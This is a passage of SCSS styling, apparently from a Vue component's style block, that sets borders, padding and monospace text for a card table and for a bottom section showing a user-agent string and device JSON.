    .simple-card-table {
      border: 1px solid $border-color;
      border-radius: 6px;
      overflow: hidden;

      .label-col {
        background-color: $bg-color-light !important;
        color: $text-light;
        font-weight: 500;
        padding-left: 15px;
      }

      .value-col {
        font-weight: bold;
        font-family: monospace;
      }

      ::v-deep th, ::v-deep td {
        padding: 8px 10px;
      }
    }
  }

  .bottom-device-ua {
    width: 100%;
    margin-top: 20px;
    border-top: 1px solid $border-color;
    padding-top: 15px;

    h4 {
      font-size: 14px;
      color: $primary-color;
      margin: 0 0 5px 0;
    }

    .ua-text, .device-json-text {
      font-size: 12px;
      font-family: monospace;
      color: $text-dark;
      background-color: #f8f8f8;
      padding: 5px 10px;
      border-radius: 4px;
      margin: 0 0 10px 0;
      white-space: pre-wrap;
      word-wrap: break-word;
      overflow-x: auto;
    }
  }
}
</style>
